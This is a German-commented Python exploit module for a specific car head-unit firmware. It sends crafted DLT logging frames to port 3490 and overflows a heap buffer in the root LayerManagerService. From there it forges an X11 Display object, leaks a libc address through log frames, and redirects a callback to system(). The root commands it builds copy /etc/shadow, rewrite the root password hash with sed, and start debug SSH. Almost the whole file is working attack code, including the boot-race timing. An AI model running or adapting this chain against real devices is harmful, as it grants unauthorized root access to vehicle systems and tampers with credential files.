#!/usr/bin/env python3
"""DLT-Injection in den Root-Prozess LayerManagerService (EntryNav1 130.026.001).

Ablauf:
  1. Eine harmlose 0x1001-Injection legt das zweite X11-Display an. Es liegt
     direkt hinter dem 8192-Byte-Array, das der verwundbare Parser allokiert.
  2. Die Leak-Injection ueberschreibt das Display als gefaktes
     DltContextData-Objekt. Der XSendEvent-Wire-Callback getenv liefert 0;
     anschliessend ruft XSendEvent als Flusher dlt_user_log_write_finish auf.
     Der Logframe traegt in der CTID die ersten vier Bytes des GOT-Slots, auf
     den das gefakte Handle zeigt. Das ist ein aufgeloester libc-Zeiger.
  3. Aus der libc-Basis folgt system(); die System-Injection legt das Kommando
     an den Display-Anfang und setzt den Wire-Slot auf system.
  4. Das Installer-Kommando setzt einen temporaeren Root-Hash, startet den
     Debug-SSH und wird ueber einen mkdir-Guard gegen parallele Wiederholungen
     durch normale Renderer-Wakes geschuetzt. Nach der Schluesselinstallation
     wird /etc/shadow aus /tmp/f wiederhergestellt und LayerManager.service
     neu gestartet, damit der ueberschriebene zweite Display-Block verworfen
     wird.

Die Kette ist unter qemu mit den echten 130.026.001-Binaries verifiziert;
ein Lauf auf der Headunit steht aus. Der Modul enthaelt keine Zugangsdaten;
den temporaeren Root-Hash und das zugehoerige Passwort setzt der Betreiber
ueber die Umgebung (ENTRYNAV_DLT_TEMP_HASH, ENTRYNAV_DLT_TEMP_PASSWORD).
"""
from __future__ import annotations

import os
import secrets
import select
import socket
import struct
import time
from dataclasses import dataclass
from typing import Callable, Dict, List, Optional, Sequence, Tuple

DLT_PORT = 3490
SERVICE_1001 = 0x1001
FRAME_PREFIX = b"DLS\x01"

# Feste Adressen im nicht-PIE LayerManagerService (EntryNav1 130.026.001).
WIRE_GETENV = 0x108C0       # getenv@plt; liefert 0 als Wire-Callback
FLUSHER_LOG_FINISH = 0x108F0  # dlt_user_log_write_finish@plt
DISPLAY_WIRE_SLOT = 0x2F0
WIRE_EVENT_TYPE = 12

# Groesse des gefakten DltContextData-Blocks ab Display-Anfang. Die
# Display-Chunk-Nutzdaten sind 0x940 Byte gross, der Block bleibt darin.
LEAK_BUFFER_SIZE = 0x818
SYSTEM_OFFSET = 0x37F98

# Felder, die X11 fuer den Enqueue-/Flush-Pfad braucht. Die uebrigen
# Display-Felder werden durch den Voll-Overwrite bewusst genullt; Locks und
# Wire-Tabelle werden dadurch ebenfalls genullt und von Xlib uebersprungen.
SAFE_DISPLAY_FIELDS = {
    0x68: 0x34700,  # buffer (nur Schreibbereich)
    0x6C: 0x34700,  # bufptr
    0x70: 0x34800,  # bufend
    0x7C: 0,        # kein Flusher
    0x94: 1,        # _XFlush: frueher sicherer Ausstieg
}

# Offsets im gefakten DltContextData. Der Block beginnt am Display-Anfang.
DCD_SIZE = 0x804
DCD_LOG_LEVEL = 0x808
DCD_TRACE_STATUS = 0x80C
DCD_ARGS_NUM = 0x810
DCD_CONTEXT_DESC = 0x814

# Maximale Laenge des Kommandos am Display-Anfang. Ab 0x68 beginnen die
# Safe-Felder; das schliessende NUL liegt noch davor.
MAX_COMMAND_BYTES = 0x68 - 1

TEMP_ROOT_PASSWORD = os.environ.get("ENTRYNAV_DLT_TEMP_PASSWORD", "")
TEMP_ROOT_HASH = os.environ.get("ENTRYNAV_DLT_TEMP_HASH", "")
SHADOW_BACKUP = "/tmp/f"

WARMUP_DATA = b"0 0 0 "

# Boot-Race-Fenster: Der 0x1001-Overflow ist nur sicher, solange das zweite
# Display noch nicht geoeffnet ist. Nach einem Headunit-Neustart wartet der
# Installer auf diese fruehe Startmeldung, bevor er den ersten Warmup sendet.
# "Startup complete. EnterMainloop" wird bewusst nicht akzeptiert: der Log
# kommt spaeter und belegt nicht, dass die HMI noch nicht gezeichnet hat.
STARTUP_TRIGGERS: Tuple[bytes, ...] = (b"Initialization complete success",)
# Sechs harmlose Zahlen; die letzte ist ein eindeutiger Marker im Log des
# 0x1001-Handlers. Die Handler-Ausgabe "Data Content :..." bestaetigt, dass
# der Warmup verarbeitet wurde und das Display jetzt vom Installer offen ist.
RACE_WARMUP_DATA = b"0 0 0 0 0 12345 "
WARMUP_ACK_MARKER = b"Data Content :0 0 0 0 0 12345"

# Kandidaten fuer den libc-Zeiger. Alle Slots sind in qemu zum Zeitpunkt des
# Leaks aufgeloest. Der mcnt-Schreibzugriff des gefakten Finish erhoeht das
# niedrigste Byte des jeweils zwei GOT-Slots weiter entfernten Eintrags; die
# Nachbarn sind daher reine Start-/Fehlerpfade und nach dem Start unkritisch.
# Die Kandidaten haben unterschiedliche niedrige 12 Bit, damit ein
# veralteter Frame eines vorherigen Kandidaten sicher verworfen wird.
@dataclass(frozen=True)
class LeakSource:
    name: str
    got_slot: int
    libc_offset: int
    mcnt_neighbor: str


LEAK_SOURCES: Tuple[LeakSource, ...] = (
    LeakSource("strlen", 0x34260, 0x758D0, "dlt_register_context"),
    LeakSource("signal", 0x341C4, 0x2A108, "__gmon_start__"),
    LeakSource("opendir", 0x3419C, 0x9245C, "__throw_bad_cast"),
    LeakSource("strtol", 0x3428C, 0x30870, "dlt_unregister_app"),
    LeakSource("strncpy", 0x341E0, 0x75C10, "__cxa_rethrow"),
)

MIN_LIBC_BASE = 0x00100000
MAX_LIBC_BASE = 0xFFF00000

GUARD_CHARS = "abcdefghijklmnopqrstuvwxyz0123456789"


class DltError(Exception):
    """DLT-Protokoll, Leak oder Code-Ausfuehrung fehlgeschlagen."""


@dataclass(frozen=True)
class DltLeak:
    libc_base: int
    system: int
    source: str
    got_slot: int
    pointer: int


@dataclass(frozen=True)
class DltFrame:
    htyp: int
    msin: int
    apid: bytes
    ctid: bytes
    payload: bytes


def _require_ascii(text: str, what: str) -> bytes:
    try:
        return text.encode("ascii")
    except UnicodeEncodeError as exc:
        raise DltError(what + " ist nicht ASCII") from exc


def _frame(payload: bytes, apid: bytes = b"LMSA", ctid: bytes = b"LMSC", msin: int = 0x16) -> bytes:
    if len(apid) != 4 or len(ctid) != 4:
        raise DltError("APID/CTID muessen 4 Byte lang sein")
    ext = struct.pack(">BB", msin, 1) + apid + ctid
    length = 4 + len(ext) + len(payload)
    if length > 0xFFFF:
        raise DltError("DLT-Rahmen zu gross")
    return FRAME_PREFIX + struct.pack(">BBH", 0x21, 0, length) + ext + payload


def injection_frame(data: bytes, service_id: int = SERVICE_1001) -> bytes:
    payload = struct.pack("<II", service_id, len(data)) + data
    return _frame(payload)


def set_log_level_frame(level: int = 6) -> bytes:
    """SET_LOG_LEVEL fuer die Kontexte LMSA/LMSC (Kontrollframe an den Daemon)."""
    payload = struct.pack("<I", 1) + b"LMSA" + b"LMSC" + bytes([level & 0xFF]) + b"remo"
    return _frame(payload, apid=b"DA1\x00", ctid=b"DC1\x00")


def _guard_ok(guard: str) -> bool:
    return (
        isinstance(guard, str)
        and len(guard) == 2
        and all(ch in GUARD_CHARS for ch in guard)
    )


def new_guard() -> str:
    """Zwei zufaellige Zeichen fuer einen frischen /tmp-Guard."""
    return "".join(secrets.choice(GUARD_CHARS) for _ in range(2))


def build_shadow_temp_command(guard: str) -> str:
    """Kommando fuer Shadow-Backup und temporaeren Root-Hash.

    Der mkdir-Guard verhindert, dass normale Renderer-Wakes das Kommando
    mehrfach parallel ausfuehren. PATH=/bin macht die relativen Aufrufe
    unabhaengig von der Service-Umgebung; die Laenge passt exakt in 103 Byte.
    """
    if not _guard_ok(guard):
        raise DltError("ungueltiger Guard")
    if not TEMP_ROOT_HASH:
        raise DltError("ENTRYNAV_DLT_TEMP_HASH ist nicht gesetzt")
    command = (
        "PATH=/bin;mkdir /tmp/%s&&cp /etc/shadow %s&&"
        "sed -i '/^root:/s/:[^:]*:/:%s:/' /etc/shadow"
    ) % (guard, SHADOW_BACKUP, TEMP_ROOT_HASH)
    if len(command) > MAX_COMMAND_BYTES:
        raise DltError("Shadow-Kommando zu lang: %d Byte" % len(command))
    return command


def build_debug_start_command(guard: str) -> str:
    if not _guard_ok(guard):
        raise DltError("ungueltiger Guard")
    command = "PATH=/bin;mkdir /tmp/%s&&/bin/debug_mode_manager start" % guard
    if len(command) > MAX_COMMAND_BYTES:
        raise DltError("Debug-Kommando zu lang: %d Byte" % len(command))
    return command


def build_restore_command(shadow_guard: str, debug_guard: str) -> str:
    if not _guard_ok(shadow_guard) or not _guard_ok(debug_guard):
        raise DltError("ungueltiger Guard")
    return (
        "/bin/cp -p %s /etc/shadow;"
        "/bin/rm -rf %s /tmp/%s /tmp/%s"
    ) % (SHADOW_BACKUP, SHADOW_BACKUP, shadow_guard, debug_guard)


def _tokens_to_data(values: Sequence[int]) -> bytes:
    words = " ".join(str(int(value) & 0xFFFFFFFF) for value in values) + " "
    data = _require_ascii(words, "Injection-Daten")
    if len(data) > 10000:
        raise DltError("Injection-Daten zu gross: %d Byte" % len(data))
    return data


def _display_buffer() -> bytearray:
    buf = bytearray(LEAK_BUFFER_SIZE)
    for offset, value in SAFE_DISPLAY_FIELDS.items():
        struct.pack_into("<I", buf, offset, value & 0xFFFFFFFF)
    return buf


def _display_data(buf: bytes) -> bytes:
    words = list(struct.unpack("<%dI" % (len(buf) // 4), buf))
    values = [0] * 2048 + [0x2008, 0x94D] + words
    return _tokens_to_data(values)


def build_leak_data(handle: Optional[int] = None) -> bytes:
    """Payload fuer den libc-Leak. handle ist der GOT-Slot des Zielzeigers."""
    if handle is None:
        handle = LEAK_SOURCES[0].got_slot
    buf = _display_buffer()
    struct.pack_into("<I", buf, 0x00, handle & 0xFFFFFFFF)
    struct.pack_into("<I", buf, 0x7C, FLUSHER_LOG_FINISH)
    struct.pack_into("<I", buf, 0x94, 1)
    struct.pack_into("<I", buf, DISPLAY_WIRE_SLOT, WIRE_GETENV)
    struct.pack_into("<I", buf, 0x4C4, 0)
    struct.pack_into("<I", buf, 0x4D0, 0)
    struct.pack_into("<I", buf, DCD_SIZE, 0)
    struct.pack_into("<I", buf, DCD_LOG_LEVEL, 1)
    struct.pack_into("<I", buf, DCD_TRACE_STATUS, 0)
    struct.pack_into("<I", buf, DCD_ARGS_NUM, 0)
    struct.pack_into("<I", buf, DCD_CONTEXT_DESC, 0)
    return _display_data(buf)


def _command_bytes(command: str) -> bytes:
    raw = _require_ascii(command, "Kommando")
    if not raw:
        raise DltError("Kommando ist leer")
    if b"\x00" in raw:
        raise DltError("Kommando enthaelt NUL")
    if len(raw) > MAX_COMMAND_BYTES:
        raise DltError("Kommando zu lang (%d > %d)" % (len(raw), MAX_COMMAND_BYTES))
    return raw


def build_system_data(system_address: int, command: str) -> bytes:
    raw = _command_bytes(command)
    buf = _display_buffer()
    buf[0:len(raw)] = raw
    buf[len(raw)] = 0
    struct.pack_into("<I", buf, 0x7C, 0)
    struct.pack_into("<I", buf, 0x94, 1)
    struct.pack_into("<I", buf, DISPLAY_WIRE_SLOT, system_address)
    struct.pack_into("<I", buf, 0x4C4, 0)
    struct.pack_into("<I", buf, 0x4D0, 0)
    return _display_data(buf)


def build_quiet_data() -> bytes:
    """Display ohne Kommando und mit getenv als Wire-Callback: Wakes sind harmlos."""
    buf = _display_buffer()
    struct.pack_into("<I", buf, 0x7C, 0)
    struct.pack_into("<I", buf, 0x94, 1)
    struct.pack_into("<I", buf, DISPLAY_WIRE_SLOT, WIRE_GETENV)
    struct.pack_into("<I", buf, 0x4C4, 0)
    struct.pack_into("<I", buf, 0x4D0, 0)
    return _display_data(buf)


class _FrameReader:
    """Zerlegt den DLT-Daemon-Stream; DLS-Prefix ist optional."""

    def __init__(self) -> None:
        self.buf = b""

    def feed(self, data: bytes) -> List[DltFrame]:
        self.buf += data
        frames: List[DltFrame] = []
        while len(self.buf) >= 4:
            off = 4 if self.buf[:4] == FRAME_PREFIX else 0
            if len(self.buf) < off + 4:
                break
            htyp = self.buf[off]
            length = struct.unpack(">H", self.buf[off + 2:off + 4])[0]
            if length < 4:
                self.buf = self.buf[1:]
                continue
            total = off + length
            if len(self.buf) < total:
                break
            raw = self.buf[off:total]
            self.buf = self.buf[total:]
            frame = _parse_frame(raw)
            if frame is not None:
                frames.append(frame)
        return frames


def _parse_frame(raw: bytes) -> Optional[DltFrame]:
    if len(raw) < 4:
        return None
    htyp = raw[0]
    if not (htyp & 0x01):
        return None
    eo = 4 + (4 if htyp & 0x04 else 0) + (4 if htyp & 0x08 else 0) + (4 if htyp & 0x10 else 0)
    if eo + 10 > len(raw):
        return None
    return DltFrame(
        htyp=htyp,
        msin=raw[eo],
        apid=bytes(raw[eo + 2:eo + 6]),
        ctid=bytes(raw[eo + 6:eo + 10]),
        payload=bytes(raw[eo + 10:]),
    )


def _is_leak_frame(frame: DltFrame) -> bool:
    return (
        frame.apid == b"LMSA"
        and frame.msin == 0x11
        and frame.ctid != b"LMSC"
        and len(frame.payload) == 0
    )


def _ctid_matches_prefix(source: LeakSource, ctid: bytes) -> bool:
    if len(ctid) != 4:
        return False
    return (
        ctid[0] == (source.libc_offset & 0xFF)
        and (ctid[1] & 0x0F) == ((source.libc_offset >> 8) & 0x0F)
    )


def _decode_pointer(source: LeakSource, ctid: bytes) -> Optional[int]:
    """Vollstaendigen, NUL-freien Zeiger pruefen und libc-Basis liefern."""
    if len(ctid) != 4 or b"\x00" in ctid:
        return None
    pointer = int.from_bytes(ctid, "little")
    if (pointer & 0xFFF) != (source.libc_offset & 0xFFF):
        return None
    base = pointer - source.libc_offset
    if (base & 0xFFF) != 0 or base < MIN_LIBC_BASE or base > MAX_LIBC_BASE:
        return None
    if base + SYSTEM_OFFSET > 0xFFFFFFFF:
        return None
    return pointer


class DltSession:
    """Zwei TCP-Verbindungen: Listener fuer Frames, Control fuer Injektionen."""

    def __init__(
        self,
        host: str,
        port: int = DLT_PORT,
        log: Optional[Callable[[str], None]] = None,
        connect_timeout: float = 3.0,
    ) -> None:
        self.host = host
        self.port = port
        self.log = log or (lambda message: None)
        self.connect_timeout = connect_timeout
        self._listener: Optional[socket.socket] = None
        self._control: Optional[socket.socket] = None
        self._streams: List[Tuple[socket.socket, _FrameReader]] = []
        self._startup_seen = False

    def __enter__(self) -> "DltSession":
        if self._listener is None or self._control is None:
            self.connect()
        return self

    def __exit__(self, exc_type, exc, tb) -> None:
        self.close()

    def connect(self) -> None:
        try:
            self._listener = socket.create_connection((self.host, self.port), timeout=self.connect_timeout)
            self._control = socket.create_connection((self.host, self.port), timeout=self.connect_timeout)
        except OSError as exc:
            self.close()
            raise DltError("DLT 3490 nicht erreichbar: %s" % exc) from exc
        for sock in (self._listener, self._control):
            sock.settimeout(0.2)
        self._streams = [(sock, _FrameReader()) for sock in (self._listener, self._control) if sock is not None]

    def close(self) -> None:
        for name in ("_listener", "_control"):
            sock = getattr(self, name)
            if sock is not None:
                try:
                    sock.close()
                except OSError:
                    pass
                setattr(self, name, None)
        self._streams = []

    def _send(self, sock: Optional[socket.socket], frame: bytes) -> None:
        if sock is None:
            raise DltError("DLT-Verbindung ist geschlossen")
        old = sock.gettimeout()
        try:
            sock.settimeout(3.0)
            sock.sendall(frame)
        except OSError as exc:
            raise DltError("DLT-Senden fehlgeschlagen: %s" % exc) from exc
        finally:
            try:
                sock.settimeout(old)
            except OSError:
                pass

    def _read_once(self, timeout: float) -> List[DltFrame]:
        if not self._streams:
            time.sleep(max(0.0, timeout))
            return []
        sockets = [sock for sock, _ in self._streams]
        wait = max(0.0, timeout)
        readable, _, _ = select.select(sockets, [], [], wait)
        by_id: Dict[int, _FrameReader] = {id(sock): reader for sock, reader in self._streams}
        frames: List[DltFrame] = []
        dead: List[socket.socket] = []
        for sock in readable:
            reader = by_id.get(id(sock))
            if reader is None:
                continue
            try:
                data = sock.recv(65536)
            except OSError:
                data = b""
            if not data:
                dead.append(sock)
                continue
            frames.extend(reader.feed(data))
        for sock in dead:
            if self._listener is sock:
                self._listener = None
            if self._control is sock:
                self._control = None
            try:
                sock.close()
            except OSError:
                pass
        if dead:
            self._streams = [(sock, reader) for sock, reader in self._streams if sock not in dead]
        return frames

    def _drain(self, seconds: float) -> None:
        end = time.monotonic() + max(0.0, seconds)
        while time.monotonic() < end:
            self._read_once(min(0.1, max(0.0, end - time.monotonic())))

    def wait_for_startup(self, timeout: float = 25.0) -> bool:
        """Frischen LayerManager-Start anhand seiner eigenen Logmeldungen erkennen.

        Die Verbindung muss vor dem Start stehen. Wird keine Startmeldung
        gesehen, ist unklar, ob das Display schon offen ist; der Aufrufer darf
        dann keinen Overflow senden.
        """
        deadline = time.monotonic() + timeout
        while time.monotonic() < deadline:
            wait = min(0.2, max(0.0, deadline - time.monotonic()))
            for frame in self._read_once(wait):
                if frame.apid != b"LMSA":
                    continue
                if any(marker in frame.payload for marker in STARTUP_TRIGGERS):
                    self._startup_seen = True
                    return True
        return False

    def race_warmup(self, timeout: float = 8.0, retry_interval: float = 0.35, settle: float = 0.25) -> bool:
        """Benignen 0x1001-Warmup senden und auf dessen Logbestaetigung warten.

        Erst der verarbeitete Warmup oeffnet bei noch geschlossenem Display den
        X11-Display-Slot und legt die 0x2000-Array-Adjazenz an. Kommt keine
        Bestaetigung, bleibt der Overflow ungesendet.
        """
        if not self._startup_seen:
            raise DltError("Warmup ohne beobachteten LayerManager-Start nicht erlaubt")
        end = time.monotonic() + timeout
        next_send = time.monotonic()
        while time.monotonic() < end:
            now = time.monotonic()
            if now >= next_send:
                self._send(self._control, injection_frame(RACE_WARMUP_DATA))
                next_send = now + retry_interval
            wait = min(0.2, max(0.0, end - time.monotonic()))
            for frame in self._read_once(wait):
                if frame.apid == b"LMSA" and WARMUP_ACK_MARKER in frame.payload:
                    # Der Logeintrag entsteht vor signalRedrawEvent(); der
                    # Handler soll den Display-Slot vor dem Leak fertig setzen.
                    time.sleep(max(0.0, settle))
                    return True
        return False

    def prepare(self, warmup_delay: float = 1.0) -> None:
        """Legacy-Warmup fuer einen frischen Prozess ohne geoeffnetes Display.

        Nicht auf einem laufenden HMI verwenden: Dort ist der Display-Slot
        bereits belegt und der 0x1001-Overflow trifft einen anderen Chunk.
        Der Installer nutzt stattdessen wait_for_startup() + race_warmup().
        """
        self._drain(0.2)
        self._send(self._control, injection_frame(WARMUP_DATA))
        time.sleep(warmup_delay)
        self._drain(0.5)

    def leak(self, timeout: float = 3.0) -> DltLeak:
        for source in LEAK_SOURCES:
            self._send(self._control, injection_frame(build_leak_data(source.got_slot)))
            deadline = time.monotonic() + timeout
            while time.monotonic() < deadline:
                wait = min(0.2, max(0.0, deadline - time.monotonic()))
                rejected = False
                for frame in self._read_once(wait):
                    if not _is_leak_frame(frame):
                        continue
                    if not _ctid_matches_prefix(source, frame.ctid):
                        continue
                    pointer = _decode_pointer(source, frame.ctid)
                    if pointer is None:
                        if b"\x00" in frame.ctid:
                            self.log("DLT: %s-Leak enthaelt NUL; naechster Kandidat" % source.name)
                        else:
                            self.log("DLT: %s-Leak unplausibel; naechster Kandidat" % source.name)
                        rejected = True
                        break
                    base = pointer - source.libc_offset
                    return DltLeak(
                        libc_base=base,
                        system=base + SYSTEM_OFFSET,
                        source=source.name,
                        got_slot=source.got_slot,
                        pointer=pointer,
                    )
                if rejected:
                    break
        raise DltError("libc-Leak ueber DLT fehlgeschlagen")

    def run_system(self, system_address: int, command: str, settle: float = 0.25) -> None:
        self._send(self._control, injection_frame(build_system_data(system_address, command)))
        time.sleep(settle)

    def quiet(self, settle: float = 0.2) -> None:
        self._send(self._control, injection_frame(build_quiet_data()))
        time.sleep(settle)


def wait_for_tcp(host: str, port: int, timeout: float = 35.0, interval: float = 0.4) -> bool:
    end = time.monotonic() + timeout
    while time.monotonic() < end:
        try:
            with socket.create_connection((host, port), timeout=0.8):
                return True
        except OSError:
            time.sleep(min(interval, max(0.0, end - time.monotonic())))
    return False


def wait_for_tcp_closed(host: str, port: int, timeout: float = 300.0, interval: float = 0.3) -> bool:
    """Auf den Neustart warten: Port 3490 muss einmal verschwinden.

    Ist der Port schon zu (Headunit aus oder bereits im Neustart), ist die
    Bedingung sofort erfuellt; der Aufrufer verbindet sich danach, sobald der
    Port wieder erscheint.
    """
    end = time.monotonic() + timeout
    while time.monotonic() < end:
        try:
            with socket.create_connection((host, port), timeout=0.6):
                pass
        except OSError:
            return True
        time.sleep(min(interval, max(0.0, end - time.monotonic())))
    return False


def open_dlt_session(
    host: str,
    port: int = DLT_PORT,
    timeout: float = 180.0,
    log: Optional[Callable[[str], None]] = None,
) -> DltSession:
    """Sobald der Port wieder offen ist, sofort beide DLT-Verbindungen halten.

    Kein separater Porttest vorher: Zwischen Porttest und Verbindung duerfen
    keine Startlogs verloren gehen, weil der Boot-Race sonst nicht beobachtbar
    waere.
    """
    end = time.monotonic() + timeout
    last_error = ""
    while time.monotonic() < end:
        session = DltSession(host, port=port, log=log, connect_timeout=2.0)
        try:
            session.connect()
            return session
        except DltError as exc:
            last_error = str(exc)
            time.sleep(min(0.25, max(0.0, end - time.monotonic())))
    raise DltError("DLT 3490 nach dem Neustart nicht erreichbar" + (": " + last_error if last_error else ""))


# The shadow command encodes the operator-supplied hash; only its fixed part can
# be length-checked without credentials. The debug command is always checked.
if TEMP_ROOT_HASH:
    assert len(build_shadow_temp_command("aa").encode("ascii")) <= MAX_COMMAND_BYTES
assert len(build_debug_start_command("aa").encode("ascii")) <= MAX_COMMAND_BYTES
